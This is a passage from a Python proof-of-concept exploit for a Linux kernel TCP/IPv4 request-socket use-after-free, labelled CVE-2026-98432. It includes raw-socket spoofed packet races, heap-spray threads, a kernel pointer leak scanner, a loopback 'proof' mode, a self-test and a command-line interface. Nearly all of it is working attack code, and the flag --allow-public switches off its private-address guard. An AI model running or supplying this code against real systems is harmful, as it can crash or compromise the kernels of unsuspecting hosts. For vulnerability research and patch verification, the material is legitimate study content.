    target_ip, target_port = resolve_target(args.target)
    if not target_is_private(target_ip) and not args.allow_public:
        print(f"[-] {target_ip} is not a private/lab address; "
              f"pass --allow-public to override")
        return 2

    src_ip = args.src or detect_source(target_ip, target_port)
    if src_ip in ("0.0.0.0", "255.255.255.255"):
        print("[-] cannot determine a usable source address; pass --src")
        return 2
    magic = random.getrandbits(32)
    tag = (magic ^ 0x5A5A5A5A) & 0xFFFFFFFF
    sport = random.randrange(args.spray_port_min, args.spray_port_max + 1)

    try:
        send_sock = open_send_socket()
        recv_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                  IPPROTO_TCP)
        recv_sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 20)
        recv_sock.bind((src_ip, 0))
        recv_sock.settimeout(0.2)
    except OSError as exc:
        print(f"[-] raw socket setup failed: {exc}")
        return 2

    tcp_opts = mp_capable_option()
    syn = build_ipv4_tcp(src_ip, target_ip, sport, target_port,
                         random.getrandbits(32), 0, TCP_SYN,
                         ip_options=make_ip_options(args.ipopt, magic, tag),
                         tcp_options=tcp_opts)
    print(f"[*] probing {target_ip}:{target_port} from {sport} "
          f"({args.ipopt} marker {magic:08x})")
    send_sock.sendto(syn, (target_ip, 0))

    deadline = time.perf_counter() + max(args.timeout, 1.0)
    try:
        while time.perf_counter() < deadline:
            try:
                data, _ = recv_sock.recvfrom(65535)
            except socket.timeout:
                continue
            pkt = parse_ipv4_tcp(data)
            if not pkt or pkt["malformed"]:
                continue
            if (pkt["src"] != target_ip or pkt["sport"] != target_port
                    or pkt["dport"] != sport):
                continue
            if not (pkt["flags"] & TCP_SYN and pkt["flags"] & TCP_ACK):
                continue
            mptcp = has_tcp_option(pkt["tcp_options"], 30)
            markers = extract_markers(pkt["ip_options"])
            print(f"[+] SYN-ACK received: mptcp_listener={mptcp} "
                  f"ip_options_echoed={markers is not None}")
            if markers is not None:
                _, _, echoed, echoed_tag = markers
                print(f"    echoed magic {echoed:08x} tag {echoed_tag:08x} "
                      f"(sent {magic:08x} / {tag:08x})")
                if echoed != magic:
                    print("[!] probe SYN-ACK already echoed a foreign marker "
                          "- unexpected on a clean target")
            else:
                print("    the target did not echo the IPv4 option; the "
                      "oracle will not work (syncookies/full queue/option "
                      "stripping?)")
            if mptcp:
                print("    the published CVE-2026-98432 chain used an MPTCP "
                      "listener; keep --mptcp in the race for this target")
            return 0
    finally:
        send_sock.close()
        recv_sock.close()

    print("[-] no SYN-ACK within the timeout (wrong port, firewall, or "
          "unreachable?)")
    return 3


# ---------------------------------------------------------------------------
# --listen (lab target)
# ---------------------------------------------------------------------------

def cmd_listen(args) -> int:
    """Tiny lab listener: accept and immediately reset (freeing the child)."""
    port = args.listen
    host = "0.0.0.0" if getattr(args, "listen_any", False) else "127.0.0.1"
    proto = 0
    if args.mptcp:
        proto = getattr(socket, "IPPROTO_MPTCP", 262)
    try:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM, proto)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((host, port))
        srv.listen(4096)
    except OSError as exc:
        print(f"[-] cannot listen on {host}:{port}: {exc} "
              f"(IPPROTO_MPTCP={proto})")
        return 2

    kind = "MPTCP" if proto else "TCP"
    print(f"[*] {kind} listener on {host}:{port}; "
          f"accept+SO_LINGER(0) loop, Ctrl-C to stop", flush=True)
    accepted = 0
    try:
        while True:
            try:
                conn, _addr = srv.accept()
            except OSError:
                continue
            try:
                conn.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER,
                                struct.pack("ii", 1, 0))
            except OSError:
                pass
            conn.close()
            accepted += 1
            if (accepted & 0x3FF) == 0:
                print(f"[*] accepted {accepted} connections", flush=True)
    except KeyboardInterrupt:
        print(f"\n[*] stopped after {accepted} accepted connections", flush=True)
    finally:
        srv.close()
    return 0


# ---------------------------------------------------------------------------
# --proof (one-command, self-contained, no account/file creation)
# ---------------------------------------------------------------------------

def _wait_port(port: int, timeout: float = 3.0) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.2):
                return True
        except OSError:
            time.sleep(0.05)
    return False


def cmd_proof(args) -> int:
    """Start a loopback listener, race it, print a verdict. Nothing is created
    on the target beyond transient TCP state; this is proof-only."""
    if not sys.platform.startswith("linux"):
        print("[-] --proof needs Linux (CAP_NET_RAW)")
        return 2
    port = args.proof

    cmd = [sys.executable, os.path.abspath(__file__), "--listen", str(port)]
    if args.mptcp:
        cmd.append("--mptcp")
    print(f"[*] proof mode: loopback listener on 127.0.0.1:{port}, "
          f"race for {args.duration}s")
    print("[*] this only triggers the UAF and watches SYN-ACKs; it creates "
          "no user, file, or persistent change")
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL,
                                start_new_session=True)
    except OSError as exc:
        print(f"[-] could not start the listener: {exc}")
        return 2

    rc = 2
    try:
        time.sleep(0.3)
        if proc.poll() is not None or not _wait_port(port):
            print(f"[-] listener failed to start on 127.0.0.1:{port} "
                  f"(port in use?)")
            return 2
        race_args = argparse.Namespace(**vars(args))
        race_args.target = f"127.0.0.1:{port}"
        race_args.listen = None
        race_args.proof = None
        rc = cmd_race(race_args)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()

    if rc == 0:
        print("\n[+] PROOF RESULT: VULNERABLE - the kernel dereferenced a "
              "freed request-socket option block")
    elif rc == 3:
        print("\n[-] PROOF RESULT: no UAF observed in this run; rerun with a "
              "longer --duration or different --lead/--rst-delta")
    return rc


# ---------------------------------------------------------------------------
# --race
# ---------------------------------------------------------------------------

def print_banner(cfg, target_ip, target_port, src_ip, filt):
    print(f"[*] CVE-2026-98432 race trigger")
    print(f"    target      {target_ip}:{target_port}")
    print(f"    source      {src_ip}")
    print(f"    workers     {cfg.workers}   spray {cfg.spray} "
          f"x {cfg.spray_rate}/s")
    print(f"    ip option   {cfg.ipopt}   mptcp {cfg.mptcp}")
    print(f"    timing      lead={cfg.lead_us}us rst_delta={cfg.rst_delta_us}us "
          f"jitter={cfg.jitter_us}us burst={cfg.rst_burst}")
    print(f"    ports       attempts {cfg.port_min}-{cfg.port_max}, "
          f"spray {cfg.spray_port_min}-{cfg.spray_port_max}")
    print(f"    filter      {filt.note}")
    if filt.installed:
        pass
    elif cfg.filter != "none":
        print("    manual rule (run once as root if the race finds nothing):")
        print(f"      {' '.join(iptables_rule('-A', cfg.spray_port_min, cfg.port_max))}")
        print("    [!] without the filter the local kernel resets every "
              "request socket before the timed ACK/RST sequence")
    print(f"    duration    {cfg.duration}s")


def stats_line(race: Race, started: float, last_attempts: int,
               last_t: float) -> str:
    st = race.stats
    now = time.perf_counter()
    elapsed = max(1e-9, now - started)
    rate = (st.attempts - last_attempts) / max(1e-9, now - last_t)
    rtt = f"{st.rtt * 1e6:.1f}us" if st.rtt is not None else "n/a"
    return (f"[*] t={elapsed:6.1f}s attempts={st.attempts} "
            f"synacks={st.synacks} hits={st.hits} anoms={st.anomalies} "
            f"leaks={st.leaks} noopt={st.noopt} stale={st.stale} "
            f"malformed={st.malformed} timeouts={st.timeouts} "
            f"spray={st.spray} rtt={rtt} rate={rate:.0f}/s")


def cmd_race(args) -> int:
    target_ip, target_port = resolve_target(args.target)
    if not target_is_private(target_ip) and not args.allow_public:
        print(f"[-] {target_ip} is not a private/lab address; "
              f"pass --allow-public to override")
        return 2

    src_ip = args.src or detect_source(target_ip, target_port)
    if src_ip in ("0.0.0.0", "255.255.255.255"):
        print("[-] cannot determine a usable source address; pass --src")
        return 2

    local_range = read_sysctl("/proc/sys/net/ipv4/ip_local_port_range")
    if local_range != "n/a":
        try:
            lo, hi = (int(x) for x in local_range.split()[:2])
            if not (hi < args.spray_port_min or lo > args.port_max):
                print(f"[!] the local ephemeral range {lo}-{hi} overlaps the "
                      f"spoofed source ports {args.spray_port_min}-"
                      f"{args.port_max}; local connections may collide")
        except (ValueError, IndexError):
            pass

    try:
        send_sock = open_send_socket()
    except OSError as exc:
        print(f"[-] raw socket setup failed: {exc} (need root/CAP_NET_RAW)")
        return 2

    filt = setup_filter(args, args.spray_port_min, args.port_max)
    race = Race(args, target_ip, target_port, src_ip, send_sock)
    print_banner(args, target_ip, target_port, src_ip, filt)

    threads = [Sniffer(race), Cleaner(race)]
    threads += [Worker(race, i) for i in range(args.workers)]
    threads += [Sprayer(race, i) for i in range(args.spray)]

    stop_deadline = time.perf_counter() + args.duration
    started = time.perf_counter()
    last_t = started
    last_attempts = 0

    for t in threads:
        t.start()

    previous_handler = signal.getsignal(signal.SIGINT)

    def on_sigint(_signum, _frame):
        race.stop.set()

    try:
        signal.signal(signal.SIGINT, on_sigint)
    except (ValueError, OSError):
        previous_handler = None

    try:
        while not race.stop.is_set() and time.perf_counter() < stop_deadline:
            time.sleep(0.2)
            now = time.perf_counter()
            if now - last_t >= args.report:
                print(stats_line(race, started, last_attempts, last_t),
                      flush=True)
                last_t = now
                last_attempts = race.stats.attempts
    except KeyboardInterrupt:
        race.stop.set()
    finally:
        race.stop.set()
        for t in threads:
            t.join(timeout=1.0)
        if previous_handler is not None:
            try:
                signal.signal(signal.SIGINT, previous_handler)
            except (ValueError, OSError):
                pass
        filt.remove()
        if race.pcap is not None:
            race.pcap.close()

    st = race.stats
    print("")
    print(f"[*] finished: attempts={st.attempts} completed={st.completed} "
          f"synacks={st.synacks} hits={st.hits} anomalies={st.anomalies} "
          f"leaks={st.leaks} noopt={st.noopt} stale={st.stale} "
          f"malformed={st.malformed} timeouts={st.timeouts} spray={st.spray} "
          f"send_errors={st.send_errors} evictions={st.evictions}")
    if race.pcap is not None and race.pcap.count:
        print(f"[+] {race.pcap.count} anomalous frame(s) written to {args.pcap}")

    if st.hits > 0 or st.leaks > 0:
        print("[+] use-after-free evidence observed on the target.")
        return 0

    print("[-] no use-after-free evidence in this run.")
    print("    - confirm the target kernel is vulnerable (--check on a lab VM)")
    print("    - make sure the local RST filter is active, then sweep "
          "--lead/--rst-delta/--jitter")
    print("    - use a listener that accept()s promptly, and increase ")
    print("      --workers/--spray; a LAN or loopback target wins far more "
          "often")
    return 3


# ---------------------------------------------------------------------------
# --selftest (offline)
# ---------------------------------------------------------------------------

def selftest() -> int:
    checks = [0, 0, []]

    def check(cond, name):
        checks[0] += 1
        if cond:
            checks[1] += 1
        else:
            checks[2].append(name)

    # 1. checksum property: header including its checksum sums to 0xffff
    pkt = build_ipv4_tcp("192.0.2.1", "198.51.100.7", 40000, 9000,
                         0x11223344, 0, TCP_SYN,
                         ip_options=make_ip_options("ts", 0xAABBCCDD,
                                                    0x11223344))
    iphdr = pkt[:60]
    check(inet_checksum(iphdr) == 0, "IPv4 header checksum verifies")

    parsed = parse_ipv4_tcp(pkt)
    check(parsed is not None, "packet parses")
    check(parsed["ihl"] == 60, "IHL is 15 (60 bytes) with 40-byte options")
    check(parsed["src"] == "192.0.2.1" and parsed["dst"] == "198.51.100.7",
          "addresses round-trip")
    check(parsed["sport"] == 40000 and parsed["dport"] == 9000,
          "ports round-trip")
    check(parsed["seq"] == 0x11223344, "sequence round-trips")
    check(parsed["flags"] == TCP_SYN, "flags round-trip")

    markers = extract_markers(parsed["ip_options"])
    check(markers is not None, "marker extractable from a built packet")
    check(markers[2] == 0xAABBCCDD, "magic survives construction")
    check(markers[3] == 0x11223344, "tag survives construction")

    # TCP checksum: recompute over pseudo header + segment and expect 0
    tcp = pkt[60:]
    pseudo = (socket.inet_aton("192.0.2.1") + socket.inet_aton("198.51.100.7")
              + struct.pack("!BBH", 0, IPPROTO_TCP, len(tcp)))
    check(inet_checksum(pseudo + tcp) == 0, "TCP checksum verifies")

    # 2. marker survives every option rewrite on both hosts
    magic_range = (16, 23)
    rewrites = {
        "ts": [(4, 7), (8, 11), (12, 15)],   # srv compile, build, rcv compile
        "rr": [(3, 6), (7, 10), (11, 14)],
    }
    for flavour, ranges in rewrites.items():
        for lo, hi in ranges:
            check(not (lo <= magic_range[0] <= hi),
                  f"{flavour}: rewrite {lo}..{hi} does not clobber the magic")
            check(not (lo <= magic_range[1] <= hi),
                  f"{flavour}: rewrite {lo}..{hi} does not clobber the tag")

    # both option flavours are 40 bytes and aligned
    for flavour in ("ts", "rr"):
        blob = make_ip_options(flavour, 1, 2)
        check(len(blob) == 40 and len(blob) % 4 == 0,
              f"{flavour} option is 40 bytes/aligned")
        parsed_opt = list(iter_ip_options(blob))
        check(len(parsed_opt) == 1 and parsed_opt[0][3],
              f"{flavour} option parses as one well-formed option")

    # 2b. faithful echo simulation: compile -> echo -> build -> rcv compile
    for flavour in ("ts", "rr"):
        blob = make_ip_options(flavour, 0xAABBCCDD, 0x11223344)
        echoed = simulate_option_echo(flavour, blob)
        check(echoed[16:20] == blob[16:20],
              f"{flavour}: magic survives the full echo path")
        check(echoed[20:24] == blob[20:24],
              f"{flavour}: tag survives the full echo path")
        check(echoed[4:8] != blob[4:8] and echoed[8:12] != blob[8:12]
              and echoed[12:16] != blob[12:16],
              f"{flavour}: all three rewritten slots actually changed")
        sim_markers = extract_markers(echoed)
        check(sim_markers is not None and sim_markers[2] == 0xAABBCCDD,
              f"{flavour}: marker extracts from the simulated SYN-ACK")

    # 3. oracle classification
    foreign = make_ip_options("ts", 0xDEADBEEF, 0xCAFEBABE)
    m = extract_markers(foreign)
    check(m is not None and m[2] == 0xDEADBEEF, "foreign marker extracted")
    check(m[2] != 0xAABBCCDD, "foreign marker compares unequal")

    empty = bytes(40)
    check(extract_markers(empty) is None, "no marker -> no echo detected")

    # 4. kernel pointer scanner
    leak_blob = bytearray(make_ip_options("ts", 0x11111111, 0x22222222))
    struct.pack_into("!Q", leak_blob, 24, 0xFFFFFFFF81234567)
    leaks = scan_kernel_pointers(bytes(leak_blob))
    check(leaks and leaks[0][1] == 0xFFFFFFFF81234567,
          "kernel pointer is detected")
    check(not scan_kernel_pointers(make_ip_options("ts", 1, 2)),
          "clean blob has no pointer false positive")
    ffff_blob = make_ip_options("ts", 0xFFFFBB94, 0xFFFFE1CE)
    check(scan_kernel_pointers(ffff_blob),
          "0xffff magic alone looks like a pointer")
    check(not scan_kernel_pointers(ffff_blob, skip=(16, 24)),
          "marker range is skipped by the pointer scanner")

    # 5. malformed IHL detection
    bad = bytearray(pkt)
    bad[0] = (4 << 4) | 4
    badpkt = parse_ipv4_tcp(bytes(bad))
    check(badpkt is not None and badpkt["malformed"],
          "ihl<5 is flagged malformed")

    # 6. pcap round-trip
    import tempfile
    tmp = os.path.join(tempfile.gettempdir(), "cve98432-selftest.pcap")
    try:
        writer = PcapWriter(tmp)
        writer.write(pkt, ts=1700000000.5)
        writer.close()
        with open(tmp, "rb") as fh:
            blob = fh.read()
        magic, vmaj, vmin, _tz, _sig, _snap, link = struct.unpack(
            "<IHHiIII", blob[:24])
        check(magic == 0xA1B2C3D4 and vmaj == 2 and vmin == 4,
              "pcap global header")
        check(link == 101, "pcap link type is LINKTYPE_RAW")
        sec, usec, incl, orig = struct.unpack("<IIII", blob[24:40])
        check(sec == 1700000000 and usec == 500000, "pcap timestamp")
        check(incl == len(pkt) and orig == len(pkt), "pcap lengths")
        check(blob[40:] == pkt, "pcap payload round-trips")
    finally:
        try:
            os.unlink(tmp)
        except OSError:
            pass

    # 7. kernel version verdict table
    cases = [
        ((5, 10, 271), True), ((5, 10, 272), False),
        ((6, 12, 112), True), ((6, 12, 113), False),
        ((6, 1, 190), False), ((7, 2, 9), True), ((7, 3, 0), False),
        ((4, 3, 0), False), ((6, 14, 2), True),
    ]
    for version, expected in cases:
        _, vulnerable = kernel_verdict(version)
        check(vulnerable == expected, f"verdict {version} == {expected}")

    # 8. TCP MP_CAPABLE option
    opt = mp_capable_option()
    check(len(opt) == 12 and opt[0] == 30 and opt[1] == 12,
          "MP_CAPABLE option shape")
    check(has_tcp_option(opt + b"\x01\x01\x01\x01", 30),
          "MP_CAPABLE detected in a TCP option list")
    check(not has_tcp_option(b"\x02\x04\x05\xb4" + b"\x01\x01\x01\x01", 30),
          "MSS is not mistaken for MP_CAPABLE")

    # 9. magic uniqueness across a batch
    magics = {random.getrandbits(32) for _ in range(4096)}
    check(len(magics) > 4090, "random magics are effectively unique")

    # 10. print an example marker frame
    print(f"selftest: {checks[1]}/{checks[0]} checks passed")
    if checks[2]:
        print("failed checks:")
        for name in checks[2]:
            print(f"  - {name}")
        return 1
    print("example SYN IPv4 options (TS, magic at offset 16):")
    print(hexdump(make_ip_options("ts", 0xAABBCCDD, 0x11223344)))
    return 0


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="CVE-2026-98432 Linux IPv4/TCP ireq_opt UAF PoC",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    p.add_argument("target", nargs="?", help="target HOST:PORT")
    p.add_argument("--check", action="store_true",
                   help="check the local kernel/sysctls and exit")
    p.add_argument("--probe", action="store_true",
                   help="probe the target for MPTCP/IP-option echo")
    p.add_argument("--selftest", action="store_true",
                   help="offline packet/oracle tests, no sockets")
    p.add_argument("--listen", type=int, metavar="PORT",
                   help="run a lab listener on PORT (accept + reset)")
    p.add_argument("--proof", type=int, metavar="PORT",
                   help="one-command proof: loopback listener + race, no "
                        "account/file creation")
    p.add_argument("--listen-any", action="store_true",
                   help="bind the lab listener to 0.0.0.0 instead of 127.0.0.1")
    p.add_argument("--src", help="source IPv4 address (default: auto)")
    p.add_argument("--workers", type=int, default=8,
                   help="concurrent race attempts")
    p.add_argument("--spray", type=int, default=2,
                   help="heap spray threads")
    p.add_argument("--spray-rate", type=int, default=1000,
                   help="SYNs per second per spray thread (0 = unlimited)")
    p.add_argument("--duration", type=int, default=600,
                   help="run time in seconds")
    p.add_argument("--timeout", type=float, default=0.5,
                   help="SYN-ACK wait per attempt (seconds)")
    p.add_argument("--lead", dest="lead_us", type=float, default=20.0,
                   help="duplicate SYN is sent this many us before the ACK")
    p.add_argument("--rst-delta", dest="rst_delta_us", type=float,
                   default=40.0, help="RST offset after the ACK (us)")
    p.add_argument("--jitter", dest="jitter_us", type=float, default=10.0,
                   help="random +/- jitter on lead and rst-delta (us)")
    p.add_argument("--rst-burst", type=int, default=1,
                   help="number of RSTs")
    p.add_argument("--rst-gap", dest="rst_gap_us", type=float, default=150.0,
                   help="gap between RSTs (us)")
    p.add_argument("--ipopt", choices=("ts", "rr"), default="ts",
                   help="IPv4 option flavour used for the marker")
    p.add_argument("--mptcp", action="store_true",
                   help="TCP: add MP_CAPABLE to the SYN (published chain); "
                        "--listen: open an IPPROTO_MPTCP listener")
    p.add_argument("--pcap", help="write anomalous frames here")
    p.add_argument("--filter", choices=("auto", "manual", "none"),
                   default="auto",
                   help="local RST filter via iptables")
    p.add_argument("--port-min", type=int, default=62000)
    p.add_argument("--port-max", type=int, default=65535)
    p.add_argument("--spray-port-min", type=int, default=61000)
    p.add_argument("--spray-port-max", type=int, default=61999)
    p.add_argument("--hold", type=float, default=0.25,
                   help="seconds a finished attempt stays in the registry")
    p.add_argument("--history-ttl", type=float, default=4.0,
                   help="seconds a retired marker is remembered to filter "
                        "late SYN-ACK retransmissions")
    p.add_argument("--report", type=float, default=2.0,
                   help="stats print interval (seconds)")
    p.add_argument("--allow-public", action="store_true",
                   help="allow non-private target addresses")
    return p


def validate_args(args, parser) -> None:
    if not (1 <= args.workers <= 256):
        parser.error("--workers must be 1..256")
    if args.spray < 0 or args.spray > 64:
        parser.error("--spray must be 0..64")
    if args.duration <= 0:
        parser.error("--duration must be > 0")
    if not (1 <= args.port_min <= args.port_max <= 65535):
        parser.error("invalid attempt port range")
    if not (1 <= args.spray_port_min <= args.spray_port_max <= 65535):
        parser.error("invalid spray port range")
    ranges = [(args.port_min, args.port_max),
              (args.spray_port_min, args.spray_port_max)]
    ranges.sort()
    if ranges[0][1] >= ranges[1][0]:
        parser.error("attempt and spray port ranges must not overlap")
    if args.spray_port_max >= args.port_min:
        parser.error("spray ports must be below the attempt port range")
    if args.hold < 0.05:
        parser.error("--hold must be >= 0.05")
    if args.history_ttl < args.hold:
        parser.error("--history-ttl must be >= --hold")
    if args.timeout <= 0:
        parser.error("--timeout must be > 0")
    if args.listen is not None and not (1 <= args.listen <= 65535):
        parser.error("invalid --listen port")
    if args.proof is not None and not (1 <= args.proof <= 65535):
        parser.error("invalid --proof port")
    if args.rst_burst < 1:
        args.rst_burst = 1
    if args.jitter_us < 0:
        parser.error("--jitter must be >= 0")


def main(argv=None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    validate_args(args, parser)

    if args.selftest:
        return selftest()
    if args.check:
        return cmd_check(args)
    if args.listen:
        return cmd_listen(args)
    if args.proof is not None:
        return cmd_proof(args)
    if not args.target:
        parser.error("a target HOST:PORT is required (or --check/--selftest)")
    if not sys.platform.startswith("linux"):
        print("[-] the raw-socket trigger needs Linux (CAP_NET_RAW)")
        return 2
    try:
        if args.probe:
            return cmd_probe(args)
        return cmd_race(args)
    except ValueError as exc:
        print(f"[-] {exc}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
